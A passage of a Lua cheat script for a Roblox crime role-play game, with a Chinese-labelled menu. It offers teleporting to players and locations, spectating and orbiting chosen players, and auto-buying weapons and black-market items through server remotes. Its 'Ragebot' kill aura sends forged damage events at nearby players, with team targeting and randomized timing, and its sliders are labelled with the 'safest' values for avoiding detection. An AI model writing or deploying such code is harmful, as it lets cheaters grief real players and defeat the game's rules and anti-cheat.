        Callback = function(Value) textPosition = Value end
    })

    ET:Dropdown({
        Title = "追踪线起点",
        Values = {"屏幕底部", "屏幕中心", "屏幕顶部"},
        Value = "屏幕底部",
        Callback = function(Value) tracerOrigin = Value end
    })
end)

ET:Divider({ Title = "" })
ET:Divider({ Title = "" })
ET:Divider({ Title = "" })
ET:Divider({ Title = "" })
ET:Divider({ Title = "" })
ET:Divider({ Title = "" }) 
    local TT = DS:Tab({ Title = "传送", Icon = "map-pin" })
local run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end

        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local Workspace   = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local playerDropdown = nil

    local tpDirection = "后面"
    local tpDistance  = 2

    local followConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
    }

    local spectateConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
        charConn   = nil,
        lastCF     = nil,
    }

    local orbitConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
        speedInput = 10,
        direction  = "顺时针",
        angle      = 0,
    }

    local function getTargetCF(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local hrp = ch:FindFirstChild("HumanoidRootPart")
            if hrp and hrp.Position.Magnitude > 1 then
                return hrp.CFrame
            end
            local part = ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.CFrame
            end
            local ok, pivot = pcall(function() return ch:GetPivot() end)
            if ok and pivot and pivot.Position.Magnitude > 1 then
                return pivot
            end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
            return CFrame.new(ap)
        end
        return spectateConfig.lastCF
    end

    local function getPlrPosAndCF(p)
        local cf = getTargetCF(p)
        if not cf then return nil, nil end
        return cf.Position, cf
    end

    local function getRelativePos(p, direction, dist)
        direction = direction or tpDirection
        dist      = dist or tpDistance
        local pos, cf = getPlrPosAndCF(p)
        if not pos then return nil end
        if not cf then
            return pos + Vector3.new(0, 3, 0)
        end

        local offset
        if direction == "前面" then
            offset = cf.LookVector * dist
        elseif direction == "后面" then
            offset = -cf.LookVector * dist
        elseif direction == "左边" then
            offset = -cf.RightVector * dist
        elseif direction == "右边" then
            offset = cf.RightVector * dist
        else
            offset = -cf.LookVector * dist
        end

        return pos + offset + Vector3.new(0, 1, 0)
    end

    local function stopFollow()
        followConfig.enabled = false
        if followConfig.connection then
            followConfig.connection:Disconnect()
            followConfig.connection = nil
        end
        if _G.StopFly then
            pcall(_G.StopFly)
        end
    end

    local function startFollow(targetName)
        stopFollow()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        followConfig.enabled = true
        followConfig.targetName = targetName

        followConfig.connection = RunService.Heartbeat:Connect(function()
            if not followConfig.enabled then return end
            if not target or not target.Parent then
                stopFollow()
                return
            end

            local char = LocalPlayer.Character
            local hrp  = char and char:FindFirstChild("HumanoidRootPart")
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            if not hrp or not hum then return end

            local relPos = getRelativePos(target)
            if not relPos then return end

            hum.PlatformStand = true
            local lookCF = CFrame.new(relPos) * hrp.CFrame.Rotation
            hrp.CFrame = lookCF
            hrp.Velocity = Vector3.zero
        end)
    end

    local function stopSpectate()
        spectateConfig.enabled = false
        spectateConfig.targetName = nil
        spectateConfig.lastCF = nil
        if spectateConfig.connection then
            spectateConfig.connection:Disconnect()
            spectateConfig.connection = nil
        end
        if spectateConfig.charConn then
            spectateConfig.charConn:Disconnect()
            spectateConfig.charConn = nil
        end
        local camera = Workspace.CurrentCamera
        if camera then

            camera.CameraType = Enum.CameraType.Custom
            local char = LocalPlayer.Character
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            if hum then
                camera.CameraSubject = hum
            end
        end
    end

    local function startSpectate(targetName)
        stopSpectate()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        local camera = Workspace.CurrentCamera
        if not camera then return end

        spectateConfig.enabled = true
        spectateConfig.targetName = targetName
        spectateConfig.lastCF = getTargetCF(target)

        local function applySubject()
            local ch = target.Character
            local hum = ch and ch:FindFirstChildOfClass("Humanoid")
            if hum then
                camera.CameraType = Enum.CameraType.Custom
                camera.CameraSubject = hum
            end
        end
        applySubject()

        spectateConfig.charConn = target.CharacterAdded:Connect(function()
            spectateConfig.lastCF = nil
            task.wait(0.5)
            if spectateConfig.enabled and spectateConfig.targetName == target.Name then
                applySubject()
            end
        end)

        spectateConfig.connection = RunService.RenderStepped:Connect(function()
            if not spectateConfig.enabled then return end
            if not target or not target.Parent then
                stopSpectate()
                return
            end

            local ch = target.Character
            local hum = ch and ch:FindFirstChildOfClass("Humanoid")
            if hum then

                if camera.CameraSubject ~= hum then
                    camera.CameraType = Enum.CameraType.Custom
                    camera.CameraSubject = hum
                end
            else

                local ap = target:GetAttribute("CharacterPosition")
                    or target:GetAttribute("DelayedCharacterPosition")
                if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
                    local camCF = camera.CFrame

                    camera.CFrame = CFrame.new(ap + Vector3.new(0, 5, 0)) * camCF.Rotation
                end
            end
        end)
    end

    local function stopOrbit()
        orbitConfig.enabled = false
        orbitConfig.targetName = nil
        if orbitConfig.connection then
            orbitConfig.connection:Disconnect()
            orbitConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startOrbit(targetName)
        stopOrbit()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        orbitConfig.enabled = true
        orbitConfig.targetName = targetName
        orbitConfig.angle = 0

        orbitConfig.connection = RunService.Heartbeat:Connect(function(dt)
            if not orbitConfig.enabled then return end
            if not target or not target.Parent then
                stopOrbit()
                return
            end

            local baseCF = getTargetCF(target)
            if not baseCF then return end

            local degPerSec = orbitConfig.speedInput * 10
            local dirSign = (orbitConfig.direction == "逆时针") and -1 or 1
            orbitConfig.angle = orbitConfig.angle + math.rad(degPerSec) * dt * dirSign

            local r = tpDistance
            local ox = math.cos(orbitConfig.angle) * r
            local oz = math.sin(orbitConfig.angle) * r

            local orbitPos = baseCF.Position + Vector3.new(ox, 1, oz)

            local lookCF = CFrame.lookAt(orbitPos, baseCF.Position)
            hum.PlatformStand = true
            hrp.CFrame = lookCF
            hrp.Velocity = Vector3.zero
        end)
    end

    local function RefreshPlayerList()
        if playerDropdown then
            pcall(function()
                if playerDropdown.Remove then playerDropdown:Remove()
                elseif playerDropdown.Destroy then playerDropdown:Destroy() end
            end)
            playerDropdown = nil
        end

        local newNames = {"无"}
        for _, p in ipairs(plrs:GetPlayers()) do
            if p ~= lp then table.insert(newNames, p.Name) end
        end

        if C.tpTarget and C.tpTarget ~= "无" then
            local found = false
            for _, name in ipairs(newNames) do
                if name == C.tpTarget then
                    found = true
                    break
                end
            end
            if not found then C.tpTarget = "无" end
        end

        playerDropdown = TT:Dropdown({
            Title = "选择传送玩家",
            Values = newNames,
            Value = C.tpTarget,
            Callback = function(name) C.tpTarget = name end
        })
    end

    RefreshPlayerList()

    TT:Dropdown({
        Title = "传送方向",
        Values = {"前面", "后面", "左边", "右边"},
        Value = "后面",
        Callback = function(v) tpDirection = v end
    })

    TT:Input({
        Title = "传送距离",
        Value = "3",
        PlaceholderText = "3",
        Callback = function(input)
            local n = tonumber(input)
            if n and n >= 0 then tpDistance = n end
        end
    })

    TT:Button({
        Title = "传送到选定玩家",
        Icon = "user",
        Callback = function()
            if not C.tpTarget or C.tpTarget == "无" then return end
            local target = plrs:FindFirstChild(C.tpTarget)
            if not target then return end
            local relPos = getRelativePos(target)
            if not relPos then return end
            _G.FlyTo(relPos)
        end
    })

    TT:Toggle({
        Title = "持续传送",
        Default = false,
        Callback = function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startFollow(C.tpTarget)
            else
                stopFollow()
            end
        end
    })

    TT:Toggle({
        Title = "查看选定玩家",
        Default = false,
        Callback = function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startSpectate(C.tpTarget)
            else
                stopSpectate()
            end
        end
    })

    TT:Toggle({
        Title = "环绕玩家",
        Default = false,
        Callback = function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startOrbit(C.tpTarget)
            else
                stopOrbit()
            end
        end
    })

    TT:Dropdown({
        Title = "环绕方向",
        Values = {"顺时针", "逆时针"},
        Value = "顺时针",
        Callback = function(v) orbitConfig.direction = v end
    })

    TT:Input({
        Title = "环绕速度",
        Value = "10",
        PlaceholderText = "10",
        Callback = function(input)
            local n = tonumber(input)
            if n and n > 0 then
                orbitConfig.speedInput = n
            end
        end
    })

    TT:Button({
        Title = "刷新玩家列表",
        Icon = "sync",
        Callback = RefreshPlayerList
    })
    TT:Divider({ Title = "" })
end)

run(function()
    local teleportData = {
        {n = "车辆经销商", p = Vector3.new(3719.9501953125, 3.018573522567749, -333.3118591308594), region = "圣奥里"},
        {n = "医院", p = Vector3.new(3980.091064453125, 2.876060724258423, -138.79454040527344), region = "圣奥里"},
        {n = "警察局", p = Vector3.new(3364.273193359375, 3.9188079834, -394.7233581542969), region = "圣奥里"},
        {n = "圣奥里修车店", p = Vector3.new(2782.46875, 2.630995750427246, -418.59930419921875), region = "圣奥里"},
        {n = "圣奥里银行", p = Vector3.new(3134.05419921875, 6.116048336029053, -171.36976623535156), region = "圣奥里"},
        {n = "圣奥里服装店", p = Vector3.new(3617.91259765625, 3.1072206497192383, -452.8206481933594), region = "圣奥里"},
        {n = "圣奥里平民重生", p = Vector3.new(3741.114990234375, 3.720573663711548, -438.1059875488281), region = "圣奥里"},
        {n = "圣奥里码头", p = Vector3.new(4527.65625, -23.968238830566406, -280.59356689453125), region = "圣奥里"},
        {n = "圣奥里餐饮店", p = Vector3.new(3182.416748046875, 3.01859188079834, 426.5179138183594), region = "圣奥里"},
        {n = "消防部门", p = Vector3.new(3578.676025390625, 8.408823013305664, 579.6567993164062), region = "圣奥里"},
        {n = "宠物店", p = Vector3.new(3678.237305, 3.017920, 693.114624), region = "圣奥里"},
        {n = "圣奥里大码头", p = Vector3.new(2736.307617, 2.630299, -1120.333008), region = "圣奥里"},
        {n = "圣奥里海滩桥下(消星点)", p = Vector3.new(3964.504395, -25.068211, -854.057251), region = "圣奥里"},
        {n = "大景超级超市", p = Vector3.new(3936.582764, 3.038293, 1136.326416), region = "大景"},
        {n = "转运中心", p = Vector3.new(4152.919922, 2.631675, 941.446045), region = "大景"},
        {n = "道路服务", p = Vector3.new(4271.332520, 2.628108, 1200.086914), region = "大景"},
        {n = "大景餐饮店", p = Vector3.new(4476.997559, 3.037825, 906.802979), region = "大景"},
        {n = "送货中心(美团外卖)", p = Vector3.new(4399.419434, 3.038999, 1609.455933), region = "大景"},
        {n = "大景卖车店", p = Vector3.new(3434.377441, 42.931786, 2687.997070), region = "大景"},
        {n = "莱斯维尔餐饮店", p = Vector3.new(753.757812, 3.039824, 998.132996), region = "莱斯维尔"},
        {n = "莱斯维尔服装店", p = Vector3.new(820.745117, 2.766988, 1047.445679), region = "莱斯维尔"},
        {n = "莱斯维尔自由广场", p = Vector3.new(926.523376, 2.630995, 865.764771), region = "莱斯维尔"},
        {n = "莱斯维尔码头(游艇)", p = Vector3.new(947.840210, -22.529087, 1216.085693), region = "莱斯维尔"},
        {n = "米尔顿左上加油站", p = Vector3.new(1145.635742, 2.630916, -864.273682), region = "米尔顿"},
        {n = "米尔顿右下加油站", p = Vector3.new(-1646.802734, 2.630164, 1812.894653), region = "米尔顿"},
        {n = "米尔顿上方加油站", p = Vector3.new(-900.701660, 2.630927, 1124.683105), region = "米尔顿"},
        {n = "米尔顿居民区", p = Vector3.new(-528.565552, 2.630996, 1331.981689), region = "米尔顿"},
        {n = "约克镇小银行", p = Vector3.new(-668.217224, 2.630995, -65.347839), region = "约克镇"},
        {n = "约克镇修车厂", p = Vector3.new(-407.163025, 3.076807, -6.098211), region = "约克镇"},
        {n = "约克镇枪店", p = Vector3.new(-323.869293, 3.037825, 37.149670), region = "约克镇"},
        {n = "约克镇重生点", p = Vector3.new(-219.560318, 3.039824, -85.725433), region = "约克镇"},
        {n = "约克镇当铺", p = Vector3.new(-168.513733, 3.039000, -106.926529), region = "约克镇"},
        {n = "约克镇卫星车", p = Vector3.new(-302.093567, 3.037825, -167.621017), region = "约克镇"},
        {n = "约克镇中心点", p = Vector3.new(-275.995209, 2.630996, -139.985352), region = "约克镇"},
        {n = "黑色市场", p = Vector3.new(1038.969849, -22.732950, 895.430237), region = "其他"},
        {n = "鱼夫码头", p = Vector3.new(-50.147552, -24.555279, 1462.145996), region = "其他"},
        {n = "农场", p = Vector3.new(-1268.339233, 2.572412, 2560.060303), region = "其他"},
        {n = "监狱门口", p = Vector3.new(-1697.931885, 2.630666, 1284.567383), region = "其他"},
        {n = "监狱广场", p = Vector3.new(-1600.602417, 2.631028, 1268.060059), region = "其他"},
        {n = "代尔山", p = Vector3.new(847.062988, 194.115753, -326.212708), region = "其他"},
        {n = "水帘洞(消星点)", p = Vector3.new(3040.956055, 109.688538, 2711.069336), region = "其他"},
        {n = "大桥", p = Vector3.new(949.014954, 25.215754, 2897.654785), region = "其他"},
        {n = "地图右下(消星点)", p = Vector3.new(-1651.385010, 2.414712, 3225.278320), region = "其他"},
        {n = "下部加油站", p = Vector3.new(2270.378174, 2.630927, 154.161484), region = "其他"},
        {n = "游戏厅", p = Vector3.new(2934.893799, 2.956458, 1693.660034), region = "其他"},
        {n = "高尔夫", p = Vector3.new(2280.767090, 3.037836, 1982.357300), region = "其他"},
        {n = "修船厂", p = Vector3.new(4096.405273, -30.401447, 2865.045166), region = "其他"},
        {n = "最近提款机", p = nil}
    }

    local locationNames = {}
    for _, data in ipairs(teleportData) do
        table.insert(locationNames, data.n)
    end

    local selectedLocation = locationNames[1] or "无"

    local function getObjPos(obj)
        if not obj then return nil end

        local part = obj:FindFirstChild("PrimaryPart")
            or obj:FindFirstChild("HumanoidRootPart")
            or obj:FindFirstChildWhichIsA("BasePart")

        if part and part.Position.Magnitude > 1 then
            return part.Position
        end

        local ok, pivot = pcall(function()
            return obj:GetPivot()
        end)
        if ok and pivot and pivot.Position.Magnitude > 1 then
            return pivot.Position
        end

        return nil
    end

    local function flyNearestATM()
        local character = game.Players.LocalPlayer.Character
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        local myPos = rootPart.Position

        local interactive = workspace:FindFirstChild("World")
        if interactive then
            interactive = interactive:FindFirstChild("Interactive")
        end
        if not interactive then return end

        local nearestATM, nearestPos, nearestDist = nil, nil, math.huge

        for _, obj in ipairs(interactive:GetChildren()) do
            if obj.Name == "ATM" and obj:IsA("Model") then
                local pos = getObjPos(obj)
                if pos then
                    local dist = (pos - myPos).Magnitude
                    if dist < nearestDist then
                        nearestDist = dist
                        nearestATM = obj
                        nearestPos = pos
                    end
                end
            end
        end

        if nearestATM and nearestPos then
            local part = nearestATM:FindFirstChild("PrimaryPart")
                or nearestATM:FindFirstChildWhichIsA("BasePart")
            if part then
                _G.FlyTo(part.Position + part.CFrame.LookVector * 3)
            else
                _G.FlyTo(nearestPos)
            end
        end
    end

    TT:Dropdown({
        Title = "选择传送地点",
        Values = locationNames,
        Value = selectedLocation,
        Callback = function(name) selectedLocation = name end
    })
    TT:Button({
        Title = "传送到选定地点",
        Icon = "paper-plane",
        Callback = function()
            if not selectedLocation or selectedLocation == "无" then return end
            if selectedLocation == "最近提款机" then
                flyNearestATM()
            else
                for _, data in ipairs(teleportData) do
                    if data.n == selectedLocation then
                        _G.FlyTo(data.p)
                        break
                    end
                end
            end
        end
    })
end)

    local RageTab    = DS:Tab({ Title = "Ragebot", Icon = "bot" })
local RageConfig = {
    enabled = false,
    range = 15,
    interval = 0.45,
    bodyPart = "Head",
    jobCheck =false,
    wallCheck = false,
    aliveCheck = false,
    requireTool = false,
    combatCheck = false,
    policeLock = false,
    civilianLock = false,
    beam = false,
    damageFactor = 1.0,
    headChance = 0.7,
    missChance = 0.15,
    jitter = 0.15,
    turnBefore = true,
    oneTarget = true,
    _last = 0,
    _gap = 0.45,
    _kills = 0,
    _hits = 0,
}
local RageBodyParts = {
    ["头部"] = "Head",
    ["躯干"] = "Torso",
    ["左臂"] = "LeftArm",
    ["右臂"] = "RightArm",
    ["左腿"] = "LeftLeg",
    ["右腿"] = "RightLeg",
}

local function RageIsTargetAllowed(player)
    if not player then return false end
    if RageConfig.policeLock then
        local team = player.Team
        if not team then return false end
        return team.Name == "Police"
    end

    if RageConfig.civilianLock then
        local team = player.Team
        if not team then return false end
        return team.Name == "Civilian"
    end

    return true
end

local function RageIsPlayerInCombat(player)
    if not player or player == lp then return false end
    if not RageConfig.combatCheck then return true end
    if player:GetAttribute("CombatMode") then
        return true
    end
    if player:GetAttribute("Pursuit") then
        return true
    end
    return false
end

local function RageCreateBeam(startPos, endPos)
    local part1 = Instance.new("Part")
    part1.Anchored = true
    part1.CanCollide = false
    part1.Transparency = 1
    part1.Size = Vector3.new(0.1, 0.1, 0.1)
    part1.Position = startPos
    part1.Parent = workspace
    local part2 = Instance.new("Part")
    part2.Anchored = true
    part2.CanCollide = false
    part2.Transparency = 1
    part2.Size = Vector3.new(0.1, 0.1, 0.1)
    part2.Position = endPos
    part2.Parent = workspace
    local att1 = Instance.new("Attachment")
    att1.Parent = part1
    local att2 = Instance.new("Attachment")
    att2.Parent = part2
    local beam1 = Instance.new("Beam")
    beam1.Color = ColorSequence.new(Color3.fromRGB(0, 0, 0))
    beam1.Transparency = NumberSequence.new(0)
    beam1.Width0 = 0.25
    beam1.Width1 = 0.25
    beam1.Texture = "rbxassetid://7136858729"
    beam1.TextureSpeed = 0.8
    beam1.Attachment0 = att1
    beam1.Attachment1 = att2
    beam1.Parent = part1
    local beam2 = Instance.new("Beam")
    beam2.Color = ColorSequence.new(Color3.fromRGB(180, 200, 255))
    beam2.Transparency = NumberSequence.new(0.4)
    beam2.Width0 = 0.12
    beam2.Width1 = 0.12
    beam2.Texture = "rbxassetid://7136858729"
    beam2.TextureSpeed = 1.2
    beam2.Attachment0 = att1
    beam2.Attachment1 = att2
    beam2.Parent = part1
    task.delay(math.random(5, 15) / 10, function()
        pcall(function() part1:Destroy() end)
        pcall(function() part2:Destroy() end)
    end)
end

local RageAlgorithms
local function RageGetAlgorithms()
    if RageAlgorithms then return RageAlgorithms end
    pcall(function()
        local mods = rs:FindFirstChild(S_MODS)
        local a = mods and mods:FindFirstChild("Algorithms")
        if a then RageAlgorithms = require(a) end
    end)
    return RageAlgorithms
end

local function RageGetWeapon()
    local ch = lp.Character
    if not ch then return nil, nil end
    local tool = ch:FindFirstChildOfClass("Tool")
    if not tool then return nil, nil end
    local A = RageGetAlgorithms()
    if not A then return nil, tool end
    local item
    pcall(function()
        local team = lp.Team and lp.Team.Name
        local list = team and A.availableItems and A.availableItems[team]
        if list then item = list[tool.Name] end
        if not item and A.availableItems then
            for _, v in pairs(A.availableItems) do
                if type(v) == "table" and v[tool.Name] then
                    item = v[tool.Name]
                    break
                end
            end
        end
    end)
    if not item then return nil, tool end
    local cfg
    pcall(function()
        local c = item:FindFirstChild("Config")
        if c then cfg = require(c) end
    end)
    return cfg, tool
end

local function RageCanCombat(target)
    local A = RageGetAlgorithms()
    if not A then return false end
    local ok, res = pcall(A.canCombat, A, lp, target, true)
    if not ok then return false end
    return res == true
end

local function RageKillAuraAttack()
    if not RageConfig.enabled then return end
    local _, _, myRoot = gc(lp)
    if not myRoot then return end
    local now = tick()
    if now - RageConfig._last < RageConfig._gap then return end
    local cfg, tool = RageGetWeapon()
    if RageConfig.requireTool and not tool then return end
    if cfg and cfg.DAMAGE and cfg.DAMAGE <= 0 then return end
    local myPos = myRoot.Position
    local range = RageConfig.range
    local myJob = GetPlayerJob(lp)
    local best, bestDist = nil, math.huge
    for _, p in ipairs(plrs:GetPlayers()) do
        if p == lp then continue end
        if not RageIsTargetAllowed(p) then continue end
        if RageConfig.aliveCheck and not IsAlive(p) then continue end
        local targetChar, targetHu, targetRoot = gc(p)
        if not targetChar or not targetRoot then continue end
        if targetHu.Health <= 0 then continue end
        if RageConfig.combatCheck and not RageCanCombat(p) then continue end
        if RageConfig.jobCheck then
            local targetJob = GetPlayerJob(p)
            if targetJob == myJob then continue end
        end
        local dist = (targetRoot.Position - myPos).Magnitude
        if dist > range then continue end
        if RageConfig.wallCheck then
            local head = targetChar:FindFirstChild("Head")
            if head and not CheckWall(p, head) then continue end
        end
        if dist < bestDist then
            best, bestDist = p, dist
        end
    end
    if not best then return end
    local tChar, tHu, tRoot = gc(best)
    if not tRoot then return end
    local aimPos = tRoot.Position
    if RageConfig.turnBefore then
        pcall(function()
            myRoot.CFrame = CFrame.lookAt(myPos, Vector3.new(aimPos.X, myPos.Y, aimPos.Z))
        end)
    end
    local rate = RageConfig.interval
    if cfg and cfg.RPM and cfg.RPM > 0 then
        rate = math.max(0.12, (60 / cfg.RPM) * 1.5)
    end
    RageConfig._last = now
    RageConfig._gap = rate + (math.random() * RageConfig.jitter)
    if math.random() < RageConfig.missChance then return end
    local part = "Torso"
    local factor = 1.0
    if math.random() < RageConfig.headChance then
        part = "Head"
        factor = 1.5
    end
    local origin = myPos
    local handle = tool:FindFirstChild("Handle")
    if handle then origin = handle.Position end
    local dir = aimPos - origin
    if dir.Magnitude < 0.01 then return end
    pcall(function()
        if pe then
            pe:FireServer("damage", {
                bodyParts = {{part, 1}},
                shotCode = {origin, dir.Unit},
                pos = aimPos,
                target = best,
                damageFactor = factor,
                bulletProofTool = false
            })
            RageConfig._hits = RageConfig._hits + 1
            if RageConfig.beam then RageCreateBeam(origin, aimPos) end
        end
    end)
end
task.spawn(function()
    while true do
        task.wait(0.1)
        if RageConfig.enabled then pcall(RageKillAuraAttack) end
    end
end)

RageTab:Toggle({ Title = "Ragebot", Value = false, Callback = function(state)
    RageConfig.enabled = state
    WindUI:Notify({Title="Ragebot", Content=state and "已开启" or "已关闭", Duration=2})
end })
RageTab:Slider({ Title = "攻击距离(≤20最安全)", Value = { Min = 5, Max = 60, Default = 15 }, Step = 1, Callback = function(val) RageConfig.range = val end })
RageTab:Slider({ Title = "攻击间隔(≥0.35最安全)", Value = { Min = 0.25, Max = 1.5, Default = 0.45 }, Step = 0.01, Callback = function(val) RageConfig.interval = val end })
RageTab:Dropdown({ Title = "攻击部位", Values = {"头部","躯干","左臂","右臂","左腿","右腿"}, Value = "头部", Callback = function(val) RageConfig.bodyPart = RageBodyParts[val] or "Head" end })
RageTab:Toggle({ Title = "职业检测", Value = false, Callback = function(state) RageConfig.jobCheck = state end })
RageTab:Toggle({ Title = "墙壁检测", Value = false, Callback = function(state) RageConfig.wallCheck = state end })
RageTab:Toggle({ Title = "活体检测", Value = false, Callback = function(state) RageConfig.aliveCheck = state end })
RageTab:Toggle({ Title = "战斗状态检测", Value = false, Callback = function(state) RageConfig.combatCheck = state end })
RageTab:Toggle({ Title = "锁定警察", Value = false, Callback = function(state)
    RageConfig.policeLock = state
    if state then RageConfig.civilianLock = false end
end })
RageTab:Toggle({ Title = "锁定平民", Value = false, Callback = function(state)
    RageConfig.civilianLock = state
    if state then RageConfig.policeLock = false end
end })
RageTab:Toggle({ Title = "弹道显示", Value = false, Callback = function(state) RageConfig.beam = state end })
RageTab:Divider({ Title = "" })
RageTab:Divider({ Title = "" })
RageTab:Divider({ Title = "" })
RageTab:Divider({ Title = "" })
RageTab:Divider({ Title = "" })
RageTab:Divider({ Title = "" }) 

    local ShopTab = DS:Tab({ Title = "商店", Icon = "store" })
    ShopTab:Divider({ Title = "黑市物品" })
    local BlackMarketDropdown = ShopTab:Dropdown({
        Title = "黑市物品 (多选)",
        Values = {"解密电路","撬锁装置","入侵工具","C4","绿色USB","工作人员涂鸦"},
        Value = {},
        Multi = true,
        AllowNone = true,
        Callback = function(selected) end
    })
    ShopTab:Button({ Title = "购买选中黑市物品", Callback = function()
        local selected = BlackMarketDropdown.Value
        if not selected or #selected == 0 then return end
        local itemMap = {
            ["解密电路"] = {folder="1", name="Decryption Circuit"},
            ["撬锁装置"] = {folder="2", name="Lockpick Device"},
            ["入侵工具"] = {folder="3", name="Hacking Tool"},
            ["C4"] = {folder="4", name="C4"},
            ["绿色USB"] = {folder="5", name="Green USB"},
            ["工作人员涂鸦"] = {folder="8", name="Crew Graffiti"},
        }
        for _, itemName in ipairs(selected) do
            local info = itemMap[itemName]
            if info then
                local targetFolder = rs.Stuff["Black Market"]:FindFirstChild(info.folder)
                local targetItem   = targetFolder and targetFolder:FindFirstChild(info.name)
                if targetItem and pf then
                    pf:InvokeServer("purchase", { isRestaurant = false, item = targetItem })
                    task.wait(0.5)
                end
            end
        end
    end })
    ShopTab:Divider({ Title = "武器" })
    local Weapons = {
        {Name="刀 (Knife)", Folder="1", Child="Knife"},
        {Name="战斧 (Battle Axe)", Folder="2", Child="Battle Axe"},
        {Name="蝙蝠 (Bat)", Folder="3", Child="Bat"},
        {Name="Glock 17", Folder="5", Child="Glock 17"},
        {Name="M19", Folder="6", Child="M19"},
        {Name="死神44 (Deagle 44)", Folder="7", Child="Deagle 44"},
        {Name="MAC-11", Folder="8", Child="MAC-11"},
        {Name="MP5", Folder="9", Child="MP5"},
        {Name="P90", Folder="10", Child="P90"},
        {Name="盖利尔 (Galil)", Folder="11", Child="Galil"},
        {Name="FAMAS步枪", Folder="12", Child="Famas"},
        {Name="SLR36C", Folder="13", Child="SLR36C"},
        {Name="截断 (Sawed-Off)", Folder="14", Child="Sawed-Off"},
        {Name="MPX", Folder="15", Child="MPX"},
        {Name="M4A1", Folder="16", Child="M4A1"},
        {Name="ACC Honey Badger", Folder="17", Child="ACC Honey Badger"},
        {Name="AK-47", Folder="18", Child="AK-47"},
    }
    local weaponNames = {}
    for _, w in ipairs(Weapons) do table.insert(weaponNames, w.Name) end
    local WeaponDropdown = ShopTab:Dropdown({
        Title = "武器 (多选)",
        Values = weaponNames,
        Value = {},
        Multi = true,
        AllowNone = true,
        Callback = function(selected) end
    })
    ShopTab:Button({ Title = "购买选中武器", Callback = function()
        local selected = WeaponDropdown.Value
        if not selected or #selected == 0 then return end
        for _, selectedName in ipairs(selected) do
            local weaponData = nil
            for _, w in ipairs(Weapons) do
                if w.Name == selectedName then weaponData = w; break end
            end
            if weaponData then
                local folder = rs.Stuff.Weapons:FindFirstChild(weaponData.Folder)
                if folder then
                    local itemPath = folder:FindFirstChild(weaponData.Child)
                    if itemPath and pf then
                        pf:InvokeServer("purchase", { isRestaurant = false, item = itemPath })
                        task.wait(0.5)
                    end
                end
            end
        end
    end })
local GuardTab = DS:Tab({ Title = "防护", Icon = "shield" })
GuardTab:Divider({ Title = "车辆" })

run = function(func) func() end
run(function()
    local clearCollisionsEnabled    = false
    local clearCollisionsChildAdded = nil
    local vehiclesFolder            = workspace.Gameplay:FindFirstChild("Vehicles")
    GuardTab:Toggle({
        Title = "清除附近车辆碰撞",
        Default = false,
        Callback = function(state)
            clearCollisionsEnabled = state
            if state then
                if not vehiclesFolder then
                    clearCollisionsEnabled = false
                    return
                end

                local function ClearCollisions(vehicle)
                    if not vehicle or not vehicle:IsA("Model") then return end
                    local collisions = vehicle:FindFirstChild("Collisions")
                    if collisions then
                        for _, obj in ipairs(collisions:GetChildren()) do
                            obj:Destroy()
                        end
                    end
                end

                for _, vehicle in ipairs(vehiclesFolder:GetChildren()) do
